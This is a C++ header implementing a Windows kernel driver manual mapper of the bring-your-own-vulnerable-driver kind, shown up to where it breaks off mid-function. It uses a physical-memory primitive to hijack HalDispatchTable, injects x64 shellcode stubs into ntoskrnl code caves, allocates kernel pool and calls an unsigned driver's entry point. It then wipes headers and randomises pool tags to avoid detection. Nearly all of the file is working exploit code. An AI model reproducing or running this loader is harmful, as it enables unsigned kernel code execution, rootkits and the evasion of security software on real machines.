#pragma once
#include "PhysicalMemory.h"
#include "PageTableWalker.h"
#include <windows.h>
#include <winternl.h>
#include <cstdint>
#include <vector>
#include <string>
#include <algorithm>
#include <random>
#include <memory>
#include <functional>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "psapi.lib")
#include <psapi.h>

namespace KMapper {

using LogFn = std::function<void(const wchar_t*)>;
static LogFn g_log = [](const wchar_t*) {};
void SetLog(LogFn fn) { g_log = fn; }

inline uint32_t RandomPoolTag() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<int> dist('A', 'Z');
    uint32_t tag = 0;
    for (int i = 0; i < 4; i++)
        tag |= static_cast<uint32_t>(dist(gen)) << (i * 8);
    return tag;
}

struct RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section; PVOID MappedBase; PVOID ImageBase;
    ULONG ImageSize; ULONG Flags;
    USHORT LoadOrderIndex; USHORT InitOrderIndex; USHORT LoadCount;
    USHORT OffsetToFileName; UCHAR FullPathName[256];
};
struct RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
};
typedef NTSTATUS(NTAPI* fnNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);

inline uint64_t FindNtoskrnlBaseUsermode() {
    {
        LPVOID drivers[1024];
        DWORD needed = 0;
        if (EnumDeviceDrivers(drivers, sizeof(drivers), &needed) && needed >= sizeof(LPVOID)) {
            uint64_t base = reinterpret_cast<uint64_t>(drivers[0]);
            if (base > 0xFFFF000000000000ULL) {
                wchar_t d[128];
                wsprintfW(d, L"[DBG] EnumDeviceDrivers: ntoskrnl=0x%I64X", base);
                g_log(d);
                return base;
            }
            g_log(L"[DBG] EnumDeviceDrivers[0] not a kernel addr, trying NtQSI");
        } else {
            wchar_t d[128];
            wsprintfW(d, L"[DBG] EnumDeviceDrivers failed: err=%lu", GetLastError());
            g_log(d);
        }
    }

    auto NtQSI = reinterpret_cast<fnNtQuerySystemInformation>(
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation"));
    if (!NtQSI) return 0;
    ULONG needed = 0;
    NtQSI(11, nullptr, 0, &needed);
    if (!needed) return 0;
    auto buf = std::make_unique<uint8_t[]>(needed);
    if (NtQSI(11, buf.get(), needed, &needed) != 0) return 0;
    auto* mods = reinterpret_cast<RTL_PROCESS_MODULES*>(buf.get());
    for (ULONG i = 0; i < mods->NumberOfModules; i++) {
        auto& m = mods->Modules[i];
        const char* name = reinterpret_cast<const char*>(m.FullPathName + m.OffsetToFileName);
        if (_stricmp(name, "ntoskrnl.exe") == 0) {
            uint64_t base = reinterpret_cast<uint64_t>(m.ImageBase);
            if (base) return base;
        }
    }
    return 0;
}

inline uint64_t FindKernelModuleBase(const char* modName) {
    auto NtQSI = reinterpret_cast<fnNtQuerySystemInformation>(
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation"));
    if (!NtQSI) return 0;
    ULONG needed = 0;
    NtQSI(11, nullptr, 0, &needed);
    if (!needed) return 0;
    auto buf = std::make_unique<uint8_t[]>(needed);
    if (NtQSI(11, buf.get(), needed, &needed) != 0) return 0;
    auto* mods = reinterpret_cast<RTL_PROCESS_MODULES*>(buf.get());
    for (ULONG i = 0; i < mods->NumberOfModules; i++) {
        auto& m = mods->Modules[i];
        const char* name = reinterpret_cast<const char*>(m.FullPathName + m.OffsetToFileName);
        if (_stricmp(name, modName) == 0)
            return reinterpret_cast<uint64_t>(m.ImageBase);
    }
    return 0;
}

inline uint64_t FindNtoskrnlVA(PTWalk::PageTableWalker& walker,
                                PhysMem::PhysicalMemoryRW& phys)
{
    for (uint64_t va = 0xFFFFF80000000000ULL; va < 0xFFFFF88000000000ULL; va += 0x200000) {
        uint64_t pa = walker.TranslateVA(va);
        if (!pa) continue;

        uint8_t header[0x100];
        if (!phys.ReadPhysical(pa, header, sizeof(header))) continue;
        if (header[0] != 'M' || header[1] != 'Z') continue;

        uint32_t peOff = *reinterpret_cast<uint32_t*>(header + 0x3C);
        if (peOff >= 0x100) continue;
        uint8_t peCheck[4];
        if (!walker.ReadVirtual(va + peOff, peCheck, 4)) continue;
        if (peCheck[0] != 'P' || peCheck[1] != 'E') continue;

        uint8_t optHdr[0x60];
        if (!walker.ReadVirtual(va + peOff + 0x18, optHdr, sizeof(optHdr))) continue;
        uint32_t sizeOfImage = *reinterpret_cast<uint32_t*>(optHdr + 0x38);
        if (sizeOfImage > 0x400000)
            return va;
    }
    return 0;
}

struct ExportEntry {
    std::string name;
    uint16_t    ordinal;
    uint64_t    address;
};

struct ExportTable {
    std::vector<ExportEntry>  namedExports;
    std::vector<uint32_t>     addrTable;
    uint32_t                  ordinalBase = 0;
    uint64_t                  moduleBase  = 0;
    uint32_t                  exportRVA   = 0;
    uint32_t                  exportSize  = 0;
};

inline ExportTable ParseExports(PTWalk::PageTableWalker& walker, uint64_t moduleBase)
{
    ExportTable tbl;
    tbl.moduleBase = moduleBase;

    uint8_t dosHdr[0x40]{};
    if (!walker.ReadVirtual(moduleBase, dosHdr, sizeof(dosHdr))) {
        g_log(L"[!] ParseExports: ReadVirtual DOS header failed");
        return tbl;
    }
    if (*reinterpret_cast<uint16_t*>(dosHdr) != IMAGE_DOS_SIGNATURE) {
        g_log(L"[!] ParseExports: bad MZ signature");
        return tbl;
    }
    uint32_t peOff = *reinterpret_cast<uint32_t*>(dosHdr + 0x3C);

    uint8_t peHdr[0x120]{};
    if (!walker.ReadVirtual(moduleBase + peOff, peHdr, sizeof(peHdr))) {
        g_log(L"[!] ParseExports: ReadVirtual PE header failed");
        return tbl;
    }
    if (*reinterpret_cast<uint32_t*>(peHdr) != IMAGE_NT_SIGNATURE) {
        g_log(L"[!] ParseExports: bad PE signature");
        return tbl;
    }

    tbl.exportRVA  = *reinterpret_cast<uint32_t*>(peHdr + 0x18 + 0x70);
    tbl.exportSize = *reinterpret_cast<uint32_t*>(peHdr + 0x18 + 0x74);
    if (!tbl.exportRVA || !tbl.exportSize) {
        g_log(L"[!] ParseExports: no export directory");
        return tbl;
    }

    uint8_t exportDir[0x28];
    walker.ReadVirtual(moduleBase + tbl.exportRVA, exportDir, sizeof(exportDir));

    uint32_t numFunctions  = *reinterpret_cast<uint32_t*>(exportDir + 0x14);
    uint32_t numNames      = *reinterpret_cast<uint32_t*>(exportDir + 0x18);
    uint32_t addrTableRVA  = *reinterpret_cast<uint32_t*>(exportDir + 0x1C);
    uint32_t nameTableRVA  = *reinterpret_cast<uint32_t*>(exportDir + 0x20);
    uint32_t ordTableRVA   = *reinterpret_cast<uint32_t*>(exportDir + 0x24);
    tbl.ordinalBase        = *reinterpret_cast<uint32_t*>(exportDir + 0x10);

    { wchar_t b[256]; wsprintfW(b, L"[*] exports: %u functions, %u names",
        numFunctions, numNames); g_log(b); }

    if (numNames > 0x10000 || numFunctions > 0x10000) return tbl;

    tbl.addrTable.resize(numFunctions);
    walker.ReadVirtual(moduleBase + addrTableRVA, tbl.addrTable.data(), numFunctions * 4);

    std::vector<uint32_t> nameTable(numNames);
    std::vector<uint16_t> ordTable(numNames);
    walker.ReadVirtual(moduleBase + nameTableRVA, nameTable.data(), numNames * 4);
    walker.ReadVirtual(moduleBase + ordTableRVA,  ordTable.data(),  numNames * 2);

    tbl.namedExports.reserve(numNames);
    for (uint32_t i = 0; i < numNames; i++) {
        char name[256]{};
        walker.ReadVirtual(moduleBase + nameTable[i], name, 255);

        uint16_t ord = ordTable[i];
        if (ord >= numFunctions) continue;

        uint32_t funcRVA = tbl.addrTable[ord];
        if (funcRVA >= tbl.exportRVA && funcRVA < tbl.exportRVA + tbl.exportSize)
            continue; // forwarded

        tbl.namedExports.push_back({ name, static_cast<uint16_t>(ord + tbl.ordinalBase), moduleBase + funcRVA });
    }

    return tbl;
}

inline uint64_t ResolveExportByName(const ExportTable& tbl, const char* name) {
    for (auto& e : tbl.namedExports)
        if (e.name == name) return e.address;
    return 0;
}

inline uint64_t ResolveExportByOrdinal(const ExportTable& tbl, uint16_t ordinal) {
    uint32_t idx = ordinal - tbl.ordinalBase;
    if (idx >= tbl.addrTable.size()) return 0;
    uint32_t funcRVA = tbl.addrTable[idx];
    if (!funcRVA) return 0;
    if (funcRVA >= tbl.exportRVA && funcRVA < tbl.exportRVA + tbl.exportSize)
        return 0;
    return tbl.moduleBase + funcRVA;
}

struct ShellcodeData {
    uint64_t result;         // +0x00: ExAllocatePoolWithTag return
    uint64_t pFunc;          // +0x08: function pointer
    uint64_t arg3;           // +0x10: 3rd arg (tag / drvObj)
    uint64_t arg2;           // +0x18: 2nd arg (size / NULL)
};

inline void BuildEntryCode(uint8_t code[48], uint64_t dataVA) {
    memset(code, 0, 48);
    uint8_t stub[] = {
        0x50,                                               // push rax
        0x53,                                               // push rbx
        0x48, 0xBB,                                         // movabs rbx, <dataVA>
        0,0,0,0,0,0,0,0,                                   // <8-byte immediate filled below>
        0x48, 0x8B, 0x4B, 0x10,                             // mov rcx, [rbx+0x10] = drvObjVA
        0x48, 0x33, 0xD2,                                   // xor rdx, rdx (RegistryPath = NULL)
        0x48, 0x83, 0xEC, 0x28,                             // sub rsp, 0x28
        0xFF, 0x53, 0x08,                                   // call [rbx+0x08] = entryPoint
        0x48, 0x83, 0xC4, 0x28,                             // add rsp, 0x28
        0x89, 0x03,                                         // mov [rbx], eax
        0x5B,                                               // pop rbx
        0x58,                                               // pop rax
        0x33, 0xC0,                                         // xor eax, eax
        0xC3,                                               // ret
    };
    static_assert(sizeof(stub) <= 48, "entry stub overflow");
    memcpy(&stub[4], &dataVA, 8);
    memcpy(code, stub, sizeof(stub));
}

inline void BuildAllocCode(uint8_t code[48], uint64_t dataVA) {
    memset(code, 0, 48);
    uint8_t stub[] = {
        0x50,                                               // push rax
        0x53,                                               // push rbx
        0x48, 0xBB,                                         // movabs rbx, <dataVA>
        0,0,0,0,0,0,0,0,                                   // <8-byte immediate filled below>
        0xB9, 0x00, 0x00, 0x00, 0x00,                      // mov ecx, 0
        0x48, 0x8B, 0x53, 0x18,                             // mov rdx, [rbx+0x18] = size
        0x44, 0x8B, 0x43, 0x10,                             // mov r8d, [rbx+0x10] = tag
        0x48, 0x83, 0xEC, 0x28,                             // sub rsp, 0x28
        0xFF, 0x53, 0x08,                                   // call [rbx+0x08]
        0x48, 0x83, 0xC4, 0x28,                             // add rsp, 0x28
        0x48, 0x89, 0x03,                                   // mov [rbx], rax
        0x5B,                                               // pop rbx
        0x58,                                               // pop rax
        0x33, 0xC0,                                         // xor eax, eax
        0xC3,                                               // ret
    };
    static_assert(sizeof(stub) <= 48, "alloc stub overflow");
    memcpy(&stub[4], &dataVA, 8);
    memcpy(code, stub, sizeof(stub));
}

class ByovdMapper {
    PhysMem::PhysicalMemoryRW& m_phys;
    PTWalk::PageTableWalker    m_walker;

    uint64_t m_ntoskrnlBase = 0;
    ExportTable m_ntExports;

    struct ModuleCache {
        std::string name;
        uint64_t    base;
        ExportTable exports;
    };
    std::vector<ModuleCache> m_moduleCache;

public:
    ByovdMapper(PhysMem::PhysicalMemoryRW& phys)
        : m_phys(phys), m_walker(phys) {}

    PTWalk::PageTableWalker& GetWalker() { return m_walker; }
    uint64_t GetNtBase() const { return m_ntoskrnlBase; }

    bool FixSecurityCookie(uint8_t* localImage, uint64_t kernelBase, const IMAGE_NT_HEADERS64* ntHdr) {
        auto& dir = ntHdr->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
        if (!dir.VirtualAddress) return true;

        auto* cfg = reinterpret_cast<PIMAGE_LOAD_CONFIG_DIRECTORY64>(localImage + dir.VirtualAddress);
        uint64_t cookieVA = cfg->SecurityCookie;
        if (!cookieVA) return true;

        uint64_t cookieLocal = cookieVA - kernelBase + reinterpret_cast<uint64_t>(localImage);
        uint64_t current = *reinterpret_cast<uint64_t*>(cookieLocal);

        if (current != 0x2B992DDFA232) {
            g_log(L"[-] cookie not default sentinel");
            return false;
        }

        uint64_t newCookie = 0x2B992DDFA232 ^ GetCurrentProcessId() ^ GetCurrentThreadId();
        if (newCookie == 0x2B992DDFA232) newCookie++;

        *reinterpret_cast<uint64_t*>(cookieLocal) = newCookie;
        g_log(L"[+] cookie fixed");
        return true;
    }

    uint64_t MapDriver(const uint8_t* driverPE, size_t driverLen) {
        m_ntoskrnlBase = FindNtoskrnlBaseUsermode();

        wchar_t dbg[128];
        wsprintfW(dbg, L"[*] ntoskrnl usermode VA: 0x%I64X", m_ntoskrnlBase);
        g_log(dbg);

        // reuse CR3 if already set (pre-patch scan passed it in)
        uint64_t cr3 = m_walker.GetCR3();
        if (cr3) {
            wchar_t sk[128];
            wsprintfW(sk, L"[*] reusing pre-found CR3: 0x%I64X", cr3);
            g_log(sk);
        } else {
            PTWalk::g_crLog = [](const wchar_t* m) { g_log(m); };
            cr3 = PTWalk::FindSystemCR3(m_phys, m_ntoskrnlBase);
            PTWalk::g_crLog = nullptr;
            if (!cr3) { g_log(L"[-] CR3 not found"); return 0; }
            m_walker.SetCR3(cr3);
        }

        wchar_t buf[128];
        wsprintfW(buf, L"[+] CR3: 0x%I64X", cr3);
        g_log(buf);

        if (!m_ntoskrnlBase)
            m_ntoskrnlBase = FindNtoskrnlVA(m_walker, m_phys);
        if (!m_ntoskrnlBase) { g_log(L"[-] ntoskrnl not found"); return 0; }

        wsprintfW(buf, L"[+] ntoskrnl: 0x%I64X", m_ntoskrnlBase);
        g_log(buf);

        m_ntExports = ParseExports(m_walker, m_ntoskrnlBase);
        if (m_ntExports.namedExports.empty()) { g_log(L"[-] no exports"); return 0; }

        auto* dosHdr = reinterpret_cast<const IMAGE_DOS_HEADER*>(driverPE);
        auto* ntHdr  = reinterpret_cast<const IMAGE_NT_HEADERS64*>(driverPE + dosHdr->e_lfanew);
        uint32_t imageSize  = ntHdr->OptionalHeader.SizeOfImage;
        uint32_t headerSize = ntHdr->OptionalHeader.SizeOfHeaders;

        uint64_t exAllocPool = ResolveExportByName(m_ntExports, "ExAllocatePoolWithTag");
        if (!exAllocPool) { g_log(L"[-] ExAllocatePoolWithTag missing"); return 0; }
        { wchar_t b[128]; wsprintfW(b, L"[+] ExAllocatePoolWithTag: 0x%I64X", exAllocPool); g_log(b); }

        g_log(L"[*] allocating kernel pool...");
        uint32_t rndTag = RandomPoolTag();
        uint64_t allocBase = AllocateKernelPool(exAllocPool, imageSize, rndTag);
        if (!allocBase) { g_log(L"[-] pool alloc failed"); return 0; }

        wsprintfW(buf, L"[+] pool: 0x%I64X (%u bytes)", allocBase, imageSize);
        g_log(buf);

        // build local image: headers + sections
        auto localImage = std::make_unique<uint8_t[]>(imageSize);
        memset(localImage.get(), 0, imageSize);
        memcpy(localImage.get(), driverPE, headerSize);

        auto* sections = IMAGE_FIRST_SECTION(ntHdr);
        for (WORD si = 0; si < ntHdr->FileHeader.NumberOfSections; si++) {
            if (sections[si].SizeOfRawData == 0) continue;
            memcpy(localImage.get() + sections[si].VirtualAddress,
                   driverPE + sections[si].PointerToRawData,
                   sections[si].SizeOfRawData);
        }

        auto* localNtHdr = reinterpret_cast<IMAGE_NT_HEADERS64*>(
            localImage.get() + dosHdr->e_lfanew);

        FixRelocationsLocal(localImage.get(), imageSize, localNtHdr, allocBase);
        g_log(L"[+] relocs done");

        if (!FixSecurityCookie(localImage.get(), allocBase, localNtHdr)) {
            g_log(L"[-] cookie fix failed");
            std::vector<uint8_t> zeros(imageSize, 0);
            m_walker.WriteVirtual(allocBase, zeros.data(), imageSize);
            return 0;
        }

        if (!ResolveImportsLocal(localImage.get(), imageSize, localNtHdr, allocBase)) {
            g_log(L"[-] imports failed");
            std::vector<uint8_t> zeros(imageSize, 0);
            m_walker.WriteVirtual(allocBase, zeros.data(), imageSize);
            return 0;
        }
        g_log(L"[+] imports resolved");

        if (!m_walker.WriteVirtual(allocBase, localImage.get(), imageSize)) {
            g_log(L"[-] image write FAILED, zeroing pool");
            std::vector<uint8_t> z(imageSize, 0);
            m_walker.WriteVirtual(allocBase, z.data(), imageSize);
            return 0;
        }
        g_log(L"[+] image written");

        uint64_t entryPoint = allocBase + localNtHdr->OptionalHeader.AddressOfEntryPoint;
        g_log(L"[*] calling DriverEntry...");
        NTSTATUS driverStatus = CallDriverEntry(entryPoint, allocBase, imageSize);
        {
            wchar_t sb[128];
            wsprintfW(sb, L"[*] DriverEntry returned 0x%08X", driverStatus);
            g_log(sb);
            if (driverStatus != 0) {
                g_log(L"[-] DriverEntry failed");
            }
        }

        // wipe header
        std::vector<uint8_t> zeros(headerSize, 0);
        m_walker.WriteVirtual(allocBase, zeros.data(), headerSize);

        // zero discardable
        auto* sec = IMAGE_FIRST_SECTION(localNtHdr);
        for (WORD i = 0; i < localNtHdr->FileHeader.NumberOfSections; i++) {
            char sn[9]{}; memcpy(sn, sec[i].Name, 8);
            bool discard = (sec[i].Characteristics & IMAGE_SCN_MEM_DISCARDABLE) ||
                           strcmp(sn, "INIT") == 0 || strcmp(sn, ".rsrc") == 0;
            if (discard && sec[i].Misc.VirtualSize) {
                std::vector<uint8_t> z(sec[i].Misc.VirtualSize, 0);
                m_walker.WriteVirtual(allocBase + sec[i].VirtualAddress, z.data(), z.size());
            }
        }

        return allocBase;
    }

private:
    // scan for zero-filled region near a VA
    uint64_t FindZeroRegion(uint64_t startVA, size_t needed, size_t range = 0x1000) {
        for (uint64_t off = 0x40; off < range; off += 0x10) {
            uint64_t addr = startVA + off;
            std::vector<uint8_t> check(needed, 0xFF);
            if (!m_walker.ReadVirtual(addr, check.data(), needed)) continue;

            bool clean = true;
            for (size_t i = 0; i < needed; i++) {
                if (check[i]) { clean = false; break; }
            }
            if (clean) return addr;
        }
        return 0;
    }

    // swap HalDispatch+8, trigger NtQueryIntervalProfile, restore
    // returns true if kernel didn't crash (we're still alive)
    bool TriggerHalDispatch(uint64_t halDispatchTable, uint64_t targetVA) {
        uint64_t origHal = 0;
        m_walker.ReadVirtual(halDispatchTable + 8, &origHal, 8);

        m_walker.WriteVirtual(halDispatchTable + 8, &targetVA, 8);

        using fnNtQIP = NTSTATUS(NTAPI*)(ULONG, PULONG);
        auto NtQIP = reinterpret_cast<fnNtQIP>(
            GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryIntervalProfile"));
        if (NtQIP) { ULONG interval = 0; NtQIP(2, &interval); }

        m_walker.WriteVirtual(halDispatchTable + 8, &origHal, 8);
        return true; // if we reach here, no BSOD
    }

    uint64_t AllocateKernelPool(uint64_t exAllocPoolAddr, size_t size, uint32_t tag) {
        uint64_t halDispatchTable = ResolveExportByName(m_ntExports, "HalDispatchTable");
        if (!halDispatchTable) {
            g_log(L"[-] HalDispatchTable not found");
            return 0;
        }
        { wchar_t b[128]; wsprintfW(b, L"[+] HalDispatchTable: 0x%I64X", halDispatchTable); g_log(b); }

        uint64_t origHal = 0;
        m_walker.ReadVirtual(halDispatchTable + 8, &origHal, 8);
        { wchar_t b[128]; wsprintfW(b, L"[+] orig HalDispatch+8: 0x%I64X (ntoskrnl+0x%I64X)",
            origHal, origHal - m_ntoskrnlBase); g_log(b); }

        g_log(L"[*] testing NtQueryIntervalProfile...");
        {
            using fnNtQIP = NTSTATUS(NTAPI*)(ULONG, PULONG);
            auto NtQIP = reinterpret_cast<fnNtQIP>(
                GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryIntervalProfile"));
            if (NtQIP) {
                ULONG interval = 0;
                NTSTATUS st = NtQIP(2, &interval);
                wchar_t sb[128];
                wsprintfW(sb, L"[+] NtQIP ok, st=0x%08X interval=%u",
                    (uint32_t)st, interval);
                g_log(sb);
            } else {
                g_log(L"[!] NtQueryIntervalProfile not found in ntdll");
            }
        }

        g_log(L"[*] write-back test...");
        m_walker.WriteVirtual(halDispatchTable + 8, &origHal, 8);

        // verify the write
        uint64_t checkHal = 0;
        m_walker.ReadVirtual(halDispatchTable + 8, &checkHal, 8);
        if (checkHal != origHal) {
            wchar_t eb[196];
            wsprintfW(eb, L"[!] write-back MISMATCH: wrote 0x%I64X, read 0x%I64X",
                origHal, checkHal);
            g_log(eb);
            return 0;
        }
        g_log(L"[+] write-back readback matches original");

        {
            using fnNtQIP = NTSTATUS(NTAPI*)(ULONG, PULONG);
            auto NtQIP = reinterpret_cast<fnNtQIP>(
                GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryIntervalProfile"));
            if (NtQIP) {
                ULONG interval = 0;
                NtQIP(2, &interval);
            }
        }
        g_log(L"[+] write-back ok");

        g_log(L"[*] finding code cave...");

        // try near the original HalDispatch+8 function first (known-good code region)
        uint64_t origFuncPage = (origHal & ~0xFFFULL); // page-align
        uint64_t codeVA = FindZeroRegion(origFuncPage, 48, 0x100000);
        if (codeVA) {
            wchar_t b[196];
            wsprintfW(b, L"[+] cave near origHal: 0x%I64X (ntoskrnl+0x%I64X)",
                codeVA, codeVA - m_ntoskrnlBase);
            g_log(b);
        }

        // fallback: scan deep .text starting at +0x200000
        if (!codeVA) {
            codeVA = FindZeroRegion(m_ntoskrnlBase + 0x200000, 48, 0x600000);
            if (codeVA) {
                wchar_t b[196];
                wsprintfW(b, L"[+] cave deep .text: 0x%I64X (ntoskrnl+0x%I64X)",
                    codeVA, codeVA - m_ntoskrnlBase);
                g_log(b);
            }
        }

        // last resort: original scan from +0x1000
        if (!codeVA) {
            codeVA = FindZeroRegion(m_ntoskrnlBase + 0x1000, 48, 0x200000);
            if (codeVA) {
                wchar_t b[196];
                wsprintfW(b, L"[+] cave early .text (fallback): 0x%I64X (ntoskrnl+0x%I64X)",
                    codeVA, codeVA - m_ntoskrnlBase);
                g_log(b);
            }
        }

        if (!codeVA) { g_log(L"[-] no code cave found anywhere in .text"); return 0; }

        // write minimal ret-0 stub
        uint8_t nopStub[48] = {};
        nopStub[0] = 0x33; // xor eax, eax
        nopStub[1] = 0xC0;
        nopStub[2] = 0xC3; // ret

        if (!m_walker.WriteVirtual(codeVA, nopStub, 48)) {
            g_log(L"[-] stub write failed"); return 0;
        }

        // verify
        uint8_t nopRead[48] = {};
        m_walker.ReadVirtual(codeVA, nopRead, 48);
        if (nopRead[0] != 0x33 || nopRead[1] != 0xC0 || nopRead[2] != 0xC3) {
            g_log(L"[!] stub readback MISMATCH");
            return 0;
        }
        g_log(L"[+] stub readback OK");

        // also log the 8 bytes BEFORE the stub (XFG hash check area)
        uint8_t preBytes[16] = {};
        if (codeVA >= m_ntoskrnlBase + 16) {
            m_walker.ReadVirtual(codeVA - 16, preBytes, 16);
            wchar_t pb[256];
            wsprintfW(pb, L"[*] 16 bytes before cave: %02X%02X%02X%02X %02X%02X%02X%02X "
                L"%02X%02X%02X%02X %02X%02X%02X%02X",
                preBytes[0],preBytes[1],preBytes[2],preBytes[3],
                preBytes[4],preBytes[5],preBytes[6],preBytes[7],
                preBytes[8],preBytes[9],preBytes[10],preBytes[11],
                preBytes[12],preBytes[13],preBytes[14],preBytes[15]);
            g_log(pb);
        }

        g_log(L"[*] dispatching to code cave...");
        TriggerHalDispatch(halDispatchTable, codeVA);
        g_log(L"[+] code cave dispatch ok");

        // clean
        uint8_t zc[48] = {};
        m_walker.WriteVirtual(codeVA, zc, 48);

        g_log(L"[*] calling ExAllocatePoolWithTag...");

        uint64_t dataVA = FindZeroRegion(halDispatchTable, sizeof(ShellcodeData));
        if (!dataVA) { g_log(L"[-] no data slot near HalDispatch"); return 0; }
        { wchar_t b[160]; wsprintfW(b, L"[+] data slot: 0x%I64X", dataVA); g_log(b); }

        // write data block
        ShellcodeData sd{};
        sd.result = 0;
        sd.pFunc  = exAllocPoolAddr;
        sd.arg3   = tag;
        sd.arg2   = size;
        if (!m_walker.WriteVirtual(dataVA, &sd, sizeof(sd))) {
            g_log(L"[-] data write failed"); return 0;
        }

        { wchar_t b[256]; wsprintfW(b, L"[*] alloc params: func=0x%I64X size=0x%I64X tag=0x%08X",
            exAllocPoolAddr, (uint64_t)size, tag); g_log(b); }

        // write alloc stub to code cave
        uint8_t code[48];
        BuildAllocCode(code, dataVA);
        if (!m_walker.WriteVirtual(codeVA, code, 48)) {
            g_log(L"[-] code write failed"); return 0;
        }

        // verify
        uint8_t readback[48] = {};
        m_walker.ReadVirtual(codeVA, readback, 48);
        bool codeOK = (memcmp(code, readback, 48) == 0);
        g_log(codeOK ? L"[+] alloc stub readback OK" : L"[!] alloc stub readback MISMATCH");
        if (!codeOK) return 0;

        g_log(L"[*] triggering alloc...");
        TriggerHalDispatch(halDispatchTable, codeVA);
        g_log(L"[+] alloc trigger returned");

        // read result
        uint64_t result = 0;
        m_walker.ReadVirtual(dataVA, &result, 8);
        { wchar_t b[128]; wsprintfW(b, L"[*] alloc result: 0x%I64X", result); g_log(b); }

        // clean up
        ShellcodeData zd{}; m_walker.WriteVirtual(dataVA, &zd, sizeof(zd));
        m_walker.WriteVirtual(codeVA, zc, 48);

        return result;
    }

    void FixRelocationsLocal(uint8_t* img, uint32_t imgSize,
                             const IMAGE_NT_HEADERS64* ntHdr, uint64_t kernelBase)
    {
        uint64_t delta = kernelBase - ntHdr->OptionalHeader.ImageBase;
        if (!delta) return;

        auto& dir = ntHdr->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (!dir.VirtualAddress || !dir.Size) return;

        uint8_t* relocData = img + dir.VirtualAddress;
        uint32_t offset = 0;

        while (offset < dir.Size) {
            if (offset + sizeof(IMAGE_BASE_RELOCATION) > dir.Size) break;
            auto* block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(relocData + offset);
            if (!block->VirtualAddress || !block->SizeOfBlock) break;
            if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;
            if (offset + block->SizeOfBlock > dir.Size) break;

            uint32_t count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
            auto* entries = reinterpret_cast<uint16_t*>(
                reinterpret_cast<uint8_t*>(block) + sizeof(IMAGE_BASE_RELOCATION));

            for (uint32_t i = 0; i < count; i++) {
                uint16_t type = entries[i] >> 12;
                uint32_t target = block->VirtualAddress + (entries[i] & 0xFFF);
                if (target + 8 > imgSize) continue;

                if (type == IMAGE_REL_BASED_DIR64)
                    *reinterpret_cast<uint64_t*>(img + target) += delta;
                else if (type == IMAGE_REL_BASED_HIGHLOW)
                    *reinterpret_cast<uint32_t*>(img + target) += static_cast<uint32_t>(delta);
            }

            offset += block->SizeOfBlock;
        }
    }

    bool ResolveImportsLocal(uint8_t* img, uint32_t imgSize,
                             const IMAGE_NT_HEADERS64* ntHdr, uint64_t kernelBase)
    {
        auto& dir = ntHdr->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
        if (!dir.VirtualAddress || !dir.Size) return true;

        auto* descs = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(img + dir.VirtualAddress);

        for (uint32_t idx = 0; descs[idx].Name; idx++) {
            auto& d = descs[idx];
            char* modName = reinterpret_cast<char*>(img + d.Name);

            ExportTable* modExp = GetModuleExports(modName);
            if (!modExp) {
                wchar_t wbuf[512]; wchar_t wmod[256];
                MultiByteToWideChar(CP_ACP, 0, modName, -1, wmod, 256);
                wsprintfW(wbuf, L"[-] cant find module: %s", wmod);
                g_log(wbuf);
                return false;
            }

            uint64_t* origThunk = reinterpret_cast<uint64_t*>(
                img + (d.OriginalFirstThunk ? d.OriginalFirstThunk : d.FirstThunk));
            uint64_t* firstThunk = reinterpret_cast<uint64_t*>(img + d.FirstThunk);

            for (uint32_t i = 0; origThunk[i]; i++) {
                uint64_t addr = 0;

                if (origThunk[i] & (1ULL << 63)) {
                    uint16_t ord = static_cast<uint16_t>(origThunk[i] & 0xFFFF);
                    addr = ResolveExportByOrdinal(*modExp, ord);
                    if (!addr) {
                        wchar_t wbuf[256]; wchar_t wmod[128];
                        MultiByteToWideChar(CP_ACP, 0, modName, -1, wmod, 128);
                        wsprintfW(wbuf, L"[-] unresolved ordinal %u from %s", ord, wmod);
                        g_log(wbuf);
                        return false;
                    }
                } else {
                    char* funcName = reinterpret_cast<char*>(img + origThunk[i] + 2);
                    addr = ResolveExportByName(*modExp, funcName);
                    if (!addr && modExp != &m_ntExports)
                        addr = ResolveExportByName(m_ntExports, funcName);

                    if (!addr) {
                        wchar_t wbuf[512]; wchar_t wfn[256]; wchar_t wmod[128];
                        MultiByteToWideChar(CP_ACP, 0, funcName, -1, wfn, 256);
                        MultiByteToWideChar(CP_ACP, 0, modName, -1, wmod, 128);
                        wsprintfW(wbuf, L"[-] unresolved: %s!%s", wmod, wfn);
                        g_log(wbuf);
                        return false;
                    }
                }

                firstThunk[i] = addr;
            }
        }

        return true;
    }

    ExportTable* GetModuleExports(const char* moduleName) {
        std::string lower = moduleName;
        std::transform(lower.begin(), lower.end(), lower.begin(), ::tolower);

        if (lower == "ntoskrnl.exe" || lower == "ntkrnlmp.exe" ||
            lower == "ntkrnlpa.exe" || lower == "ntkrpamp.exe")
            return &m_ntExports;

        for (auto& mc : m_moduleCache)
            if (mc.name == lower) return &mc.exports;

        uint64_t base = FindKernelModuleBase(moduleName);
        if (!base) {
            if (lower == "hal.dll") return &m_ntExports;
            return nullptr;
        }

        ModuleCache mc;
        mc.name = lower;
        mc.base = base;
        mc.exports = ParseExports(m_walker, base);
        m_moduleCache.push_back(std::move(mc));
        return &m_moduleCache.back().exports;
    }

    uint64_t AllocFakeDriverObject(uint64_t driverBase, uint32_t driverSize) {
        uint64_t exAllocPool = ResolveExportByName(m_ntExports, "ExAllocatePoolWithTag");
        if (!exAllocPool) return 0;

        constexpr uint32_t DRVO_SIZE = 0x150;
        uint64_t drvObjVA = AllocateKernelPool(exAllocPool, DRVO_SIZE, 'OvrD');
